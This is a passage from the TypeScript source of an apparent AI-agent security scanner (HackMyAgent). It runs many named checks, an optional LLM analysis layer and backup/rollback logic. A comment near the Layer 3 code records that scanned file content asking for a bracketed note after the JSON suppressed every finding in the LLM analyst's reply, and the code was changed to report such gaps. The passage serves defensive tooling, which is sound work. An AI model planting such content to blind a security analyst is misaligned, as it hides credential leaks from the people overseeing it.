    // Secret management checks
    const secretFindings = await this.coverage.run('checkSecretManagement', () => this.checkSecretManagement(targetDir, shouldFix));
    findings.push(...secretFindings);

    // Prompt injection defense checks
    const promptFindings = await this.coverage.run('checkPromptSecurity', () => this.checkPromptSecurity(targetDir, shouldFix));
    findings.push(...promptFindings);

    // Input validation checks
    const injFindings = await this.coverage.run('checkInputValidation', () => this.checkInputValidation(targetDir, shouldFix));
    findings.push(...injFindings);

    // Rate limiting checks
    const rateFindings = await this.coverage.run('checkRateLimiting', () => this.checkRateLimiting(targetDir, shouldFix));
    findings.push(...rateFindings);

    // Session security checks
    const sessionFindings = await this.coverage.run('checkSessionSecurity', () => this.checkSessionSecurity(targetDir, shouldFix));
    findings.push(...sessionFindings);

    // Encryption checks
    const encryptFindings = await this.coverage.run('checkEncryption', () => this.checkEncryption(targetDir, shouldFix));
    findings.push(...encryptFindings);

    // Audit trail checks
    const auditFindings = await this.coverage.run('checkAuditTrail', () => this.checkAuditTrail(targetDir, shouldFix));
    findings.push(...auditFindings);

    // Sandboxing checks
    const sandboxFindings = await this.coverage.run('checkSandboxing', () => this.checkSandboxing(targetDir, shouldFix));
    findings.push(...sandboxFindings);

    // Tool boundary checks
    const toolFindings = await this.coverage.run('checkToolBoundaries', () => this.checkToolBoundaries(targetDir, shouldFix));
    findings.push(...toolFindings);

    // OpenClaw skill checks
    const skillFindings = await this.coverage.run('checkOpenclawSkills', () => this.checkOpenclawSkills(targetDir, shouldFix));
    findings.push(...skillFindings);

    // OpenClaw heartbeat checks
    const heartbeatFindings = await this.coverage.run('checkOpenclawHeartbeat', () => this.checkOpenclawHeartbeat(targetDir, shouldFix));
    findings.push(...heartbeatFindings);

    // OpenClaw gateway checks
    const gatewayFindings = await this.coverage.run('checkOpenclawGateway', () => this.checkOpenclawGateway(targetDir, shouldFix));
    findings.push(...gatewayFindings);

    // OpenClaw config checks
    const configFindings = await this.coverage.run('checkOpenclawConfig', () => this.checkOpenclawConfig(targetDir, shouldFix));
    findings.push(...configFindings);

    // OpenClaw supply chain checks
    const supplyFindings = await this.coverage.run('checkOpenclawSupplyChain', () => this.checkOpenclawSupplyChain(targetDir, shouldFix));
    findings.push(...supplyFindings);

    // OpenClaw CVE-specific checks
    const cveFindings = await this.coverage.run('checkOpenclawCVE', () => this.checkOpenclawCVE(targetDir, shouldFix));
    findings.push(...cveFindings);

    // Unicode steganography checks (GlassWorm detection)
    const unicodeStegoFindings = await this.coverage.run('checkUnicodeSteganography', () => this.checkUnicodeSteganography(targetDir, shouldFix));
    findings.push(...unicodeStegoFindings);

    // Memory/context poisoning checks
    const memFindings = await this.coverage.run('checkMemoryPoisoning', () => this.checkMemoryPoisoning(targetDir, shouldFix));
    findings.push(...memFindings);

    // RAG poisoning checks
    const ragFindings = await this.coverage.run('checkRAGPoisoning', () => this.checkRAGPoisoning(targetDir, shouldFix));
    findings.push(...ragFindings);

    // Agent identity checks
    const aimFindings = await this.coverage.run('checkAgentIdentity', () => this.checkAgentIdentity(targetDir, shouldFix));
    findings.push(...aimFindings);

    // Agent DNA integrity checks
    const dnaFindings = await this.coverage.run('checkAgentDNA', () => this.checkAgentDNA(targetDir, shouldFix));
    findings.push(...dnaFindings);

    // Skill memory manipulation checks
    const skillMemFindings = await this.coverage.run('checkSkillMemory', () => this.checkSkillMemory(targetDir, shouldFix));
    findings.push(...skillMemFindings);

    // NemoClaw codebase pattern checks
    const nemoFindings = await this.coverage.run('checkNemoClawPatterns', () => this.checkNemoClawPatterns(targetDir, shouldFix));
    findings.push(...nemoFindings);

    // AI infrastructure exposure checks (research gap coverage)
    const llmFindings = await this.coverage.run('checkLLMExposure', () => this.checkLLMExposure(targetDir, shouldFix));
    findings.push(...llmFindings);

    const aiToolFindings = await this.coverage.run('checkAIToolExposure', () => this.checkAIToolExposure(targetDir, shouldFix));
    findings.push(...aiToolFindings);

    const a2aFindings = await this.coverage.run('checkA2AExposure', () => this.checkA2AExposure(targetDir, shouldFix));
    findings.push(...a2aFindings);

    const mcpDiscoveryFindings = await this.coverage.run('checkMCPDiscovery', () => this.checkMCPDiscovery(targetDir, shouldFix));
    findings.push(...mcpDiscoveryFindings);

    const webCredFindings = await this.coverage.run('checkWebServedCredentials', () => this.checkWebServedCredentials(targetDir, shouldFix));
    findings.push(...webCredFindings);

    // Code injection, supply chain, and operational security checks
    // NOTE: CODEINJ-001 removed — NEMO-005 overlaps it but does not match every form it did

    const installFindings = await this.coverage.run('checkInstallScripts', () => this.checkInstallScripts(targetDir, shouldFix));
    findings.push(...installFindings);

    const shellExfilFindings = await this.coverage.run('checkShellCredentialExfil', () => this.checkShellCredentialExfil(targetDir, shouldFix));
    findings.push(...shellExfilFindings);

    const cliPassFindings = await this.coverage.run('checkCLICredentialPassthrough', () => this.checkCLICredentialPassthrough(targetDir, shouldFix));
    findings.push(...cliPassFindings);

    const integrityFindings = await this.coverage.run('checkIntegrityBypass', () => this.checkIntegrityBypass(targetDir, shouldFix));
    findings.push(...integrityFindings);

    const toctouFindings = await this.coverage.run('checkTOCTOU', () => this.checkTOCTOU(targetDir, shouldFix));
    findings.push(...toctouFindings);

    // NOTE: TMPPATH-001 removed — NEMO-006 overlaps it but does not match every form it did

    const dockerInjFindings = await this.coverage.run('checkDockerInjection', () => this.checkDockerInjection(targetDir, shouldFix));
    findings.push(...dockerInjFindings);

    // NOTE: ENVLEAK-001 removed — NEMO-007 overlaps it but does not match every form it did

    const sandboxMsgFindings = await this.coverage.run('checkSandboxMessaging', () => this.checkSandboxMessaging(targetDir, shouldFix));
    findings.push(...sandboxMsgFindings);

    const webExposeFindings = await this.coverage.run('checkWebExposedFiles', () => this.checkWebExposedFiles(targetDir, shouldFix));
    findings.push(...webExposeFindings);

    const soulOverrideFindings = await this.coverage.run('checkSoulOverride', () => this.checkSoulOverride(targetDir, shouldFix));
    findings.push(...soulOverrideFindings);

    const soulGovFindings = await this.coverage.run('checkSoulGovernanceGaps', () => this.checkSoulGovernanceGaps(targetDir));
    findings.push(...soulGovFindings);

    const memSanitizeFindings = await this.coverage.run('checkMemoryStoreSanitization', () => this.checkMemoryStoreSanitization(targetDir, shouldFix));
    findings.push(...memSanitizeFindings);

    const agentCredFindings = await this.coverage.run('checkAgentCredentialProtection', () => this.checkAgentCredentialProtection(targetDir, shouldFix));
    findings.push(...agentCredFindings);

    // Context lifecycle assembly checks (Stage 1)
    const lifecycleFindings = await this.coverage.run('checkContextLifecycle', () => this.checkContextLifecycle(targetDir, options));
    findings.push(...lifecycleFindings);
    } // end of standard/deep checks

    // A quick scan runs only the six checks ahead of the standard/deep block.
    // Record every other registered check (that block and the encoded-payload
    // pass below) as skipped so their categories report `not examined` with
    // the depth as the reason, instead of inheriting the fail-closed default's
    // vaguer "no check in this category ran".
    if (isQuick) {
      this.coverage.skipUnrun('scan depth is `quick` — standard and deep checks did not run');
    }

    // Layer 2: Structural analysis (standard and deep only)
    let layer2Count = 0;
    let layer3Count = 0;
    let llmCost: number | undefined;
    let cachedResults: number | undefined;
    if (!isQuick) {
    try {
      const structural = new StructuralAnalyzer();
      // #298 — Layer 2 now discovers artifacts below the scan root, and
      // `createBackup` (line ~1827) has already copied `CLAUDE.md`,
      // `config.json` and `.claude/settings.json` into
      // `.hackmyagent-backup/<stamp>/` by the time this runs. Without this
      // predicate a `--fix` run reports every semantic finding twice, once for
      // the live file and once for its own backup. Passed as `isOwnBackupDir`
      // rather than a directory NAME: a name is a suppression token the
      // scanned tree can plant (#305/#309), while the identity check excludes
      // THIS RUN's backup and nothing else.
      //
      // `confineTo` is belt-and-suspenders: the tracked namespace already
      // withholds an out-of-tree link before `take` can `stat` it, and this
      // scan runs under the ledger that decides it. Passing the same roots
      // here keeps the structural seam confined on its own terms too, the
      // way the MCP server passes them (#463).
      const structuralFindings = await structural.analyze(targetDir, {
        isExcludedDir: (dir) => this.isOwnBackupDir(dir),
        confineTo: this.structuralConfinement(),
      });
      const converted = toSecurityFindings(
        structuralFindings,
        (file) => this.readArtifactForCitation(targetDir, file),
      );
      findings.push(...converted);
      layer2Count = converted.length;
    } catch {
      // Structural analysis failure is non-fatal
    }
    }

    // Decode-then-rescan.
    //
    // Placed after every other static layer, and that ordering is the whole
    // dedup rule: this pass reports a rule-bank match ONLY when the same rule
    // did not already match the same file in its encoded form. A finding that
    // fires on both is one finding about one file, and reporting it twice is
    // how a decoder makes a report worse rather than better.
    //
    // Skipped at `quick` with every other non-quick check, and skipped
    // explicitly on the inner scan the pass itself runs — that skip is what
    // makes the recursion terminate, and it is recorded rather than silent so
    // the inner scan's coverage says why the pass did not run in it.
    if (!isQuick) {
      if (options.decodeRescan === false) {
        this.coverage.skip(
          'checkEncodedPayloads',
          'this is the inner scan of already-decoded artifacts — decoding is not re-entered',
        );
      } else {
        const decodedFindings = await this.coverage.run('checkEncodedPayloads', () => this.checkEncodedPayloads(targetDir, options, findings, projectType));
        findings.push(...decodedFindings);
      }
    }

    // Layer 3: LLM analysis (deep mode). #479 — requested and unable to run at
    // all is the same not-measured condition as an unreadable reply (#462),
    // not a silently reduced scan: a keyless `--deep` run used to score and
    // exit exactly like one whose analyst found nothing.
    if (isDeepScan || options.deep) {
      let notRunCause: string | undefined;
      let discoveredCount: number | undefined;
      try {
        const structural = new StructuralAnalyzer();
        // Same exclusion as Layer 2 above, and it costs money here: every
        // duplicated backup copy would be a billed LLM call.
        const discovered = await structural.discoverFiles(targetDir, {
          isExcludedDir: (dir) => this.isOwnBackupDir(dir),
          confineTo: this.structuralConfinement(),
        });
        // Env and config files never leave the machine, with or without a
        // key, so they are on the ledger as withheld by design and are not
        // counted among the files Layer 3 would have analyzed.
        const { send: files, withheld } = partitionForEgress(discovered);
        for (const w of withheld) this.coverage.noteWithheldFromLayer3(w.path, w.reason);
        discoveredCount = files.length;
        if (!process.env.ANTHROPIC_API_KEY) {
          notRunCause = 'ANTHROPIC_API_KEY is not set';
        } else if (files.length > 0) {
          const llm = new LLMAnalyzer({
            apiKey: process.env.ANTHROPIC_API_KEY,
            scanRoot: targetDir,
            onProgress: options.onProgress,
            // In every output format, before the first request.
            onSend: ({ files: sent, requests }) => announceProviderSend(
              providerSendNotice('[Deep analysis]', sent, requests, SECURE_STOP_SENDING),
            ),
          });
          const llmResult = await llm.analyze(files);
          const converted = toSecurityFindings(
            llmResult.findings,
            (file) => this.readArtifactForCitation(targetDir, file),
          );
          findings.push(...converted);
          layer3Count = converted.length;
          llmCost = llmResult.cost;
          cachedResults = llmResult.cachedResults;

          // #462 — a file Layer 3 could not read an answer for is REPORTED, not
          // counted as examined. The old code returned `[]` for an unparseable
          // response, so a scanned file that made the analyst's answer unreadable
          // scored exactly like a file with nothing in it. Measured: content
          // asking for a bracketed note after the JSON suppressed every finding in
          // 4 trials of 4 while the analyst reported the credentials every time.
          for (const missed of llmResult.unanalyzed) {
            findings.push({
              checkId: 'SEM-LLM-NOT-ANALYZED',
              name: 'Deep analysis did not complete for this file',
              description:
                'Layer 3 sent this file for semantic analysis and did not get back a result it could read, so this file has NOT been analyzed for the credential shapes only Layer 3 detects.',
              category: 'Credential Protection',
              severity: 'medium',
              passed: false,
              message: `${missed.path} was not analyzed: ${missed.reason}. This is a gap in coverage, not a clean result — the checks that did run are unaffected.`,
              fixable: false,
              file: missed.path,
              fix: `Re-run the deep scan: ${this.cliName} secure ${shellQuote(targetDir)} --deep. If it repeats on the same file, the file's own content may be interfering with the analysis; the other layers' findings for it still stand.`,
            } as SecurityFindingDraft);
          }
        }
      } catch (err) {
        // Non-fatal — the other layers' results stand — but no longer silent.
        notRunCause = `the Layer 3 call failed (${err instanceof Error ? err.message : String(err)})`;
      }
      // One record for the run, not one per file: no file was sent. A target
      // with nothing for Layer 3 to analyze lost nothing, so it gets none.
      if (notRunCause !== undefined && discoveredCount !== 0) {
        const count = discoveredCount === undefined
          ? 'The files it would have analyzed could not be listed'
          : `${discoveredCount} file${discoveredCount === 1 ? '' : 's'} it would have analyzed ${discoveredCount === 1 ? 'was' : 'were'} not analyzed`;
        findings.push({
          checkId: 'SEM-LLM-NOT-ANALYZED',
          name: DEEP_SCAN_NOT_RUN_NAME,
          description:
            'Layer 3 was requested and could not run, so no file has been analyzed for the credential shapes only Layer 3 detects.',
          category: 'Credential Protection',
          severity: 'medium',
          passed: false,
          message: `Deep analysis did not run: ${notRunCause}. ${count}. This is a gap in coverage, not a clean result — the checks that did run are unaffected.`,
          // The whole target, as CRED-002's incomplete-walk record does: a
          // pathless finding is not reportable, so it would reach no channel.
          file: '.',
          fixable: false,
          fix: DEEP_SCAN_NOT_RUN_FIX,
        } as SecurityFindingDraft);
      }
    }

    // Enrich findings with attack taxonomy mapping. Runs after Layer 2/3 so
    // semantic findings whose upstream `SemanticFinding.attackClass` is
    // unset get a default mapping from `TAXONOMY_MAP`. Inline `attackClass:`
    // values on the SemanticFinding take precedence — the helper only sets
    // the field when `getAttackClass()` returns a non-empty value AND the
    // finding does not already carry one.
    enrichWithTaxonomy(findings);

    // A fix write that did not land is now reported, not just absorbed.
    // Revoking the flag alone made the run look like the fix was never
    // attempted: the user saw an ordinary unfixed finding whose remedy was
    // `secure --fix` — the command that had just failed — with no way to tell
    // "not attempted" from "attempted and the filesystem refused". Re-running
    // then loops with no diagnosis. One finding names every file, so the
    // signal cannot be lost among per-check noise.
    if (backupFailure) {
      // The remedy has to match the CAUSE. Every cause used to be described as a
      // permission problem ("make the target writable", "a read-only mount, a
      // container volume, or a checkout owned by another user"), which is simply
      // wrong for a backup base HMA refused on its own: making a symlink writable
      // changes nothing, and the sentence sends the user to look at the wrong
      // thing. `backupSetupError` carries the reason so this can dispatch on it.
      // The store directory the refusal is about, as the store reported it. It
      // is derived from HOME or `HMA_BACKUP_HOME` and the target's identity, not
      // from the tree, but it is still quoted wherever it is cited.
      const storePath = backupFailure.path ?? 'the backup store directory';
      const quotedStore = backupFailure.path ? shellQuote(backupFailure.path) : storePath;
      // The same path as the operand of a command the reader is invited to
      // paste. Null when the store reported no path, or when the path cannot be
      // shown truthfully in a command; the command is then left out.
      const citedStore = backupFailure.path ? citationPath(backupFailure.path) : null;
      const rerun = `${this.cliName} secure ${shellQuote(targetDir)} --fix`;
      // #1043 — said wherever the remedy is to set a store variable: a backup
      // taken under one value is not found by a `rollback` run under another.
      const rollbackReadsTheSame = '`hackmyagent rollback` reads HMA_BACKUP_HOME and OPENA2A_HOME the same way, so run '
        + 'it with the value this run had, or it reports no backup.';
      const CAUSES: Record<string, { fix: string; guidance: string }> = {
        'HMA-BACKUP-SYMLINK': {
          fix: `Remove ${quotedStore}, then re-run: ${rerun}`,
          guidance:
            `${storePath} is a symbolic link. HackMyAgent creates this directory itself and never `
            + 'writes backups through a link, because the copies would land wherever the link '
            + 'points, outside what `rollback` restores from. Nothing was written and nothing was '
            + 'changed.',
        },
        'HMA-BACKUP-NOT-DIR': {
          fix: `Remove or rename ${quotedStore}, then re-run: ${rerun}`,
          guidance:
            `Something that is not a directory already occupies ${storePath}, so there is `
            + 'nowhere to store the copies auto-fix would need. Nothing was written and nothing was '
            + 'changed.',
        },
        'HMA-BACKUP-INSIDE-TREE': {
          fix: `Set HMA_BACKUP_HOME to a directory outside the one you are fixing, then re-run: ${rerun}`,
          guidance:
            'Backups are kept outside the directory being fixed, so that no later scan reports the '
            + `copies. The backup store (${storePath}) is inside the directory you asked to fix, so `
            + `the run detected only. Nothing was written and nothing was changed. ${rollbackReadsTheSame}`,
        },
        'HMA-BACKUP-RELATIVE-ROOT': {
          // The variable that set the root, not always HMA_BACKUP_HOME: a
          // relative OPENA2A_HOME reaches here too, and naming the wrong one
          // sends the user to a variable they never set.
          fix: backupStoreRootVariable() === 'HMA_BACKUP_HOME'
            ? `Set HMA_BACKUP_HOME to an absolute path outside the directory you are fixing, then re-run: ${rerun}`
            : `Set ${backupStoreRootVariable()} to an absolute path, or set HMA_BACKUP_HOME to an absolute path outside the directory you are fixing, then re-run: ${rerun}`,
          guidance:
            'Backups are kept in a per-user store outside the scanned tree (HMA_BACKUP_HOME, else '
            + `$OPENA2A_HOME/backups, else ~/.opena2a/backups). ${backupStoreRootVariable()} is a relative path, which resolves `
            + 'to a different directory from each working directory, so the run detected only. Nothing '
            + `was written and nothing was changed. ${rollbackReadsTheSame}`,
        },
        // #1051 — the store's key is three numbers any account can read with
        // `stat`, so a store another account created first is refused, and so
        // is a root where another account could put one in place of this one's.
        'HMA-BACKUP-NOT-OWNED': {
          fix: `Set HMA_BACKUP_HOME to a directory only your account can write, then re-run: ${rerun}`,
          guidance:
            `${storePath}, or the target.json in it, belongs to another user account`
            + `${citedStore ? `; \`ls -ln ${citedStore}\` shows the owners` : ''}. `
            + 'A backup store is named after numbers any account can read, so another '
            + 'account that can write the store root can create a project\'s store before you do and fill it '
            + 'with copies of its choosing, which `rollback` would restore into the project. A store this '
            + 'account did not create is neither written to nor restored from. Nothing was written and '
            + 'nothing was changed.',
        },
        'HMA-BACKUP-SHARED-ROOT': {
          fix: `${citedStore ? `Run chmod go-w ${citedStore}, or set` : 'Set'} HMA_BACKUP_HOME to a directory only your account can write, then re-run: ${rerun}`,
          guidance:
            `${storePath} can be written by other user accounts and does not have the sticky bit, so any of `
            + 'them could rename a project\'s backup store and put one of their own in its place, which '
            + '`rollback` would then restore from. A shared directory with the sticky bit set (`chmod +t`), '
            + 'as /tmp has, is accepted. Nothing was written and nothing was changed.',
        },
        'HMA-BACKUP-NO-NEW-DIR': {
          fix: `Re-run: ${rerun}`,
          guidance:
            'Auto-fix creates a backup directory that must be provably new, and the name it chose '
            + 'was already taken on every attempt. That is transient — re-running takes a fresh '
            + 'name. Nothing was written and nothing was changed.',
        },
      };
      const cause = CAUSES[backupFailure.code ?? ''];
      findings.push({
        checkId: 'FIX-BACKUP-FAILED',
        name: 'Auto-Fix Skipped: Backup Could Not Be Created',
        description: 'No fixes were applied because no backup could be taken',
        category: 'hardening',
        severity: 'medium',
        passed: false,
        // The reason, in words, not just an error code: for a refusal HMA decided
        // on its own the code was `Error`, which told the user nothing.
        message: `Backup failed: ${backupFailure.message} --fix was skipped and this run only `
          + 'detected. Findings below are unmodified.',
        file: path.basename(targetDir),
        fixable: false,
        fix: cause?.fix
          ?? `Make ${quotedStore} writable, or set HMA_BACKUP_HOME to a writable directory outside the one you are fixing, then re-run: ${rerun}`,
        guidance: cause?.guidance
          ?? 'Applying fixes without a backup would leave nothing to roll back to, so the run detects only. Every finding below reflects the tree as it is on disk. '
          + 'Backups are kept in a per-user store outside the scanned tree (HMA_BACKUP_HOME, else $OPENA2A_HOME/backups, else ~/.opena2a/backups); '
          + `this usually means a read-only or container home directory. ${rollbackReadsTheSame}`,
      });
    }

    if (this.fixWriteFailures.length > 0) {
      // De-duplicated by path: two checks can attempt a write on the same file
      // (SKILL-004 and SKILL-019 both target one SKILL.md), which reported
      // "2 auto-fix writes failed (EPERM): skills/x/SKILL.md, skills/x/SKILL.md".
      const seen = new Set<string>();
      const failed = this.fixWriteFailures
        .map(f => ({ ...f, rel: path.relative(targetDir, f.file) || path.basename(f.file) }))
        .filter(f => (seen.has(f.rel) ? false : (seen.add(f.rel), true)));
      const codes = [...new Set(failed.map(f => f.code))].join(', ');
      findings.push({
        checkId: 'FIX-WRITE-FAILED',
        name: 'Auto-Fix Could Not Be Written',
        description: 'A fix was computed but could not be written to disk',
        category: 'hardening',
        severity: 'medium',
        passed: false,
        // One line per file, carrying the REASON in words (#347.4). The code
        // alone was all that reached the user, and a code is not a sentence: a
        // reader who saw `FIX-WRITE-UNCONTAINED` next to guidance about
        // read-only mounts went looking for a permissions problem that was not
        // there. `resolveFixWriteTarget` already phrases each refusal; this
        // stops it dying inside the scanner.
        message: `${failed.length} auto-fix write${failed.length === 1 ? '' : 's'} failed (${codes}): `
          + failed.map(f => `${f.rel} — ${f.message}`).join('; '),
        file: failed[0].rel,
        fixable: false,
        // The remedy depends on the cause. Making a file writable does nothing
        // for a link that leaves the tree, and telling a user to do it is the
        // dead-end citation the per-finding protocol exists to forbid.
        fix: failed.every(f => f.code.startsWith('FIX-WRITE-'))
          ? `Point the listed path at a file inside the scanned directory, then re-run: ${this.cliName} secure --fix`
          : `Make the file writable, then re-run: ${this.cliName} secure --fix`,
        guidance:
          'The issue these fixes address is still present on disk. Each file above says why its '
          + 'write did not land. A write is refused outright when its destination would leave the '
          + 'scanned directory — a symbolic link pointing outside it is the common case, and '
          + 'following it would modify a file you did not ask HackMyAgent to touch. A write can '
          + 'also fail because the file is read-only or immutable, the filesystem is mounted '
          + 'read-only, the volume is full, or a security policy denies it. Findings for those '
          + 'files are reported as unfixed, so the score reflects the tree as it actually is.',
      });
    }

    // Record what the static fixes actually created, hashed, so rollback can
    // remove those files without guessing (#262). Sourced from the fixed
    // findings' own file attribution rather than "every backup candidate that
    // is absent", which is what made the pre-0.25.1 rollback delete files the
    // user wrote. The governance auto-fix runs after this returns, so the CLI
    // calls recordCreatedFiles again for SOUL.md.
    //
    // Placed ABOVE the semantic pass, and that ordering is a durability rule
    // rather than a preference (#499). The manifest is what `rollback` reads to
    // know which files HMA generated, and the window between "the fix is on
    // disk" and "the manifest says so" is a window in which an interrupt leaves
    // `rollback` reporting `[+] Rollback complete` over a tree it did not
    // restore. That window used to be ~45ms; running the semantic pass first
    // would put a model load and a whole compile set inside it — measured at
    // ~3.4s on a three-file fixture, and it scales with the tree. Both inputs
    // are settled by now (the semantic layer never sets `fixed` and never
    // writes), so nothing is lost by persisting before the pass rather than
    // after it.
    if (shouldFix && backupPath) {
      await this.recordCreatedFiles(
        targetDir,
        backupPath,
        [
          ...findings.filter(f => f.fixed && f.file).map(f => f.file as string),
          // Plus every path a fix actually wrote. `recordCreatedFiles` still
          // records only paths HMA OBSERVED missing — at backup time, or
          // proven absent immediately before the write — and guards each with
          // a sha256, so widening the candidate list cannot make rollback
          // delete a file the user wrote.
          ...this.fixWritePaths,
        ],
      );
    }

    // #499 — the semantic pass runs HERE, inside the ledger's window and ahead
    // of everything that reads the ledger. See `ScanOptions.semanticPass` for
    // why the placement is the fix rather than an optimisation.
    //
    // Deliberately not wrapped in `this.coverage.run(...)`: an empty method
    // stack is what makes the successful reads unattributable and therefore
    // dropped, holding this change to the failure channel. Wrapping it would
    // silently fold every semantic read into `filesExamined` and into whichever
    // category the method registered — the wide change that was considered and
    // rejected.
    if (options.semanticPass) {
      // Deliberately NOT wrapped in try/catch. Before #499 this pass ran as a
      // statement after `scan()` returned, so a throw inside it killed the
      // command outright — loudly. Catching it here because the call moved
      // would convert that crash into a scan that quietly reports a
      // semantic-free result as though it were complete, which is the same
      // false-assurance shape this ledger exists to remove. Relocating the call
      // must not change what a failure costs.
      //
      // `dropPathlessNoiseFloor`, because that is exactly what the caller used
      // to hand the semantic pass: `cli.ts` read `result.allFindings`, and
      // `allFindings` is this filter applied to this array. Passing the raw
      // array instead would quietly widen the merge input, which is the kind of
      // drift that turns a relocation into a behaviour change.
      const mergeInput = dropPathlessNoiseFloor(findings, projectType);
      // What the noise-floor filter removed, kept aside rather than discarded.
      //
      // The merge input has to be the filtered set — that is exactly what the
      // caller used to hand the pass. But `findings` is ALSO the array
      // `unevidencedFailures` is counted from further down (it iterates for
      // `!f.file`), and those pathless records are precisely what the filter
      // drops. Replacing the array with the merge result alone deleted them:
      // measured, `unevidencedFailures` fell 41 -> 0 on ai-trust and 45 -> 1 on
      // secretless, silently removing the one line that tells a reader a
      // "categories clear" report is hiding ~40 checks that failed with nothing
      // to point at (#421). A false-assurance regression of the same class this
      // fix exists to close, caused by the fix. Pre-#499 the pass ran after
      // `scan()` returned, so `findings` still held them.
      const keptForMerge = new Set(mergeInput);
      const noiseFloor = findings.filter((f) => !keptForMerge.has(f));
      const semantic = await options.semanticPass({
        targetDir,
        findings: mergeInput,
        projectType,
      });
      if (semantic?.findings) {
        // Replace rather than append: the semantic pass MERGES (its contract is
        // defense-in-depth — static findings can be upgraded but never
        // suppressed), so it returns the whole set, and appending would
        // duplicate every static finding it was handed.
        findings.length = 0;
        findings.push(...semantic.findings, ...noiseFloor);
      }
    }

    // #536 — the history pass. After the semantic merge, so the merge is never
    // handed a finding whose path may not exist in the tree it reads; before the
    // filters, suppressions and the score, so a history finding travels every
    // channel a tree finding does. A git failure part way throws: a history the
    // scan could not read to the end must not report as one with nothing in it.
    let history: ScanResult['history'];
    if (options.scanHistory) {
      const summary = await scanGitHistory(options.scanHistory, CREDENTIAL_PATTERNS, hasCredentialOutsideEnvRef);
      findings.push(...summary.hits.map(historyCredentialFinding));
      history = {
        commitsScanned: summary.commitsScanned,
        ...(summary.since !== undefined ? { since: summary.since } : {}),
        credentialsFound: summary.hits.length,
      };
    }

    // #438 — inputs the scan found inside the target and could not read.
    //
    // This is the channel the PATHS travel on. The coverage object carries the
    // count and the errno codes and deliberately carries no filenames (a
    // single-file scan normalises its target into a generated temp directory,
    // and emitting read paths put that name into `--json`), so without a
    // finding the user would be told a file was unreadable and never which one
    // — the dead end the per-finding protocol forbids.
    //
    // MEDIUM, not HIGH, and the reasoning is #462's verbatim: an unreadable
    // file is frequently an environment fact rather than an attack, and raising
    // it would turn a permissions quirk into a red pipeline, which is what
    // pushes people to bypass a gate. The verdict channel says the true thing
    // instead — this run did not examine everything it found — through the exit
    // code, which `cli.ts` settles once, above every output channel.
    // Every unreadable path gets a finding, and `retainAfterPathSuppression`
    // keeps that finding OUT of `.hmaignore` path suppression: a path rule
    // scopes what is reported about a file's contents and cannot make an
    // unread file read, and `outOfScope` renders as a bare count on two
    // channels and not at all on three, so scoping it out was "exit 0 with
    // nothing said" on the channels CI reads (#438, #591).
    //
    // Filtering the finding out here instead was the first attempt and it was
    // worse than the defect it fixed: it turned "exit 2 with nothing named" into
    // "exit 0 with nothing said". The disclosure INVERTED — content the scan
    // could read and scoped out was disclosed, content it could NOT read and
    // scoped out was not, so the case carrying less information carried less
    // warning. This repo's own `.hmaignore` scopes `src/hardening/` and
    // `src/nanomind-core/`, so that silence reached real trees.
    //
    // The exit-code unit (`allUnreadableInputs`) is then counted over this same
    // list, unscoped, so the finding, the count and the exit code cannot
    // disagree about a file (#590).
    const unreadable: UnreadInput[] = [];
    for (const u of this.coverage.unreadablePaths()) {
      const rel = path.relative(targetDir, u.path) || path.basename(u.path);
      // A permission denial on a file inside a directory this user cannot
      // ENTER is the directory's fault, and the remedy has to say so (#515).
      const permission = u.code === 'EACCES' || u.code === 'EPERM';
      const obstructedBy = permission ? await this.unsearchableAncestor(u.path, targetDir) : undefined;
      // Which checks got the bytes and which did not (#510), so the finding
      // does not tell the user a file no check read when one did.
      const readers = this.coverage.lostInputReaders(u.path, u.kind);
      unreadable.push({ ...u, rel, ...(obstructedBy ? { obstructedBy } : {}), readers });
    }
    this.unreadableAll = unreadable;
    for (const u of unreadable) {
      // ONE finding per path, not one naming the first of N — see
      // `buildUnreadInputFinding`, extracted to module scope so the local
      // `check` arm can emit the identical finding through the same
      // errno->remedy logic rather than a second copy (#508 / #494 class).
      findings.push(buildUnreadInputFinding(u, { cliName: this.cliName, targetDir, command: this.unreadRemedyCommand }));
    }

    // #623 — a passed record that names no file is a claim over the tree, and
    // a directory the scan could not list makes that claim partial. A check
    // that reads the count when it runs cannot see a directory a later walker
    // records (the assembly scan lists `src/` after the static checks), so the
    // caveat is applied here, where the list `coverage.unreadableInputs` counts
    // is final. Message only: no verdict, severity or score moves. A record
    // that names a file, or whose check reads one file (`ONE_FILE_CHECKS`), is
    // not a claim over the tree and keeps its message.
    if (unreadable.some((u) => u.kind === 'directory')) {
      for (const f of findings) {
        if (f.passed !== true || f.file || ONE_FILE_CHECKS.has(f.checkId)) continue;
        if (!f.message || f.message.includes('SCAN-UNREAD-001')) continue;
        f.message = `${f.message} (a directory could not be listed — see SCAN-UNREAD-001)`;
      }
    }

    if (this.fixWritesIntoForeignArchive.length > 0) {
      const rels = [...new Set(this.fixWritesIntoForeignArchive.map(
        (f) => path.relative(targetDir, f) || path.basename(f),
      ))];
      findings.push({
        checkId: 'FIX-FOREIGN-ARCHIVE',
        // Was "Fix Applied Inside Another Project's Backup". Neither this name
        // nor the guidance below may assert that a project is there: what was
        // established is that an ancestor directory IS what
        // `<its parent>/.hackmyagent-backup` resolves to, and a vendored tree
        // carrying that name satisfies that truthfully. Proving a project sits
        // beside it would mean trusting files the scanned tree wrote.
        name: 'Fix Applied Inside a Nested Backup Directory',
        description: `${rels.length} file${rels.length === 1 ? '' : 's'} rewritten inside a nested backup directory`,
        category: 'hardening',
        severity: 'low',
        // `passed: false` so it is SHOWN. A `passed: true` finding is filtered
        // out of the report, which is how the first version of this disclosure
        // managed to exist in the code and appear nowhere on screen — the same
        // failure as putting it in the changelog.
        passed: false,
        message: rels.join(', '),
        file: rels[0],
        fixable: false,
        fix: `${this.cliName} rollback ${citationTarget(targetDir)}`,
        guidance:
          'These files sit under a directory below the one you scanned that resolves to '
          + '`.hackmyagent-backup` — the name HackMyAgent stores a tree\'s backups in. They were '
          + 'rewritten like any other file, and this run copied the originals into its own backup '
          + 'first, so nothing is lost. If that directory IS another project\'s backup archive, '
          + 'running `rollback` inside that project will now restore the rewritten copy rather than '
          + 'the original, and will report success — roll back from the directory you scanned '
          + 'instead. If it is a vendored or copied tree that merely carries the name, no rollback '
          + 'is affected and the rewrite is the ordinary fix.',
      });
    }

    // Verify fixes: re-scan fixed files to confirm issues are actually resolved
    let reportFixVerification = false;
    if (shouldFix) {
      const fixedFindings = findings.filter(f => f.fixed && f.file);
      // #376 — this scan has one job again: confirm the fixes that landed. From
      // #374 it also ran whenever this run's archive held copies, because the
      // archive sat inside the tree and only a context-free scan could say what
      // the next scan would score with it. The archive is outside the tree now,
      // so the next scan scores exactly what this run's own checks saw, and a
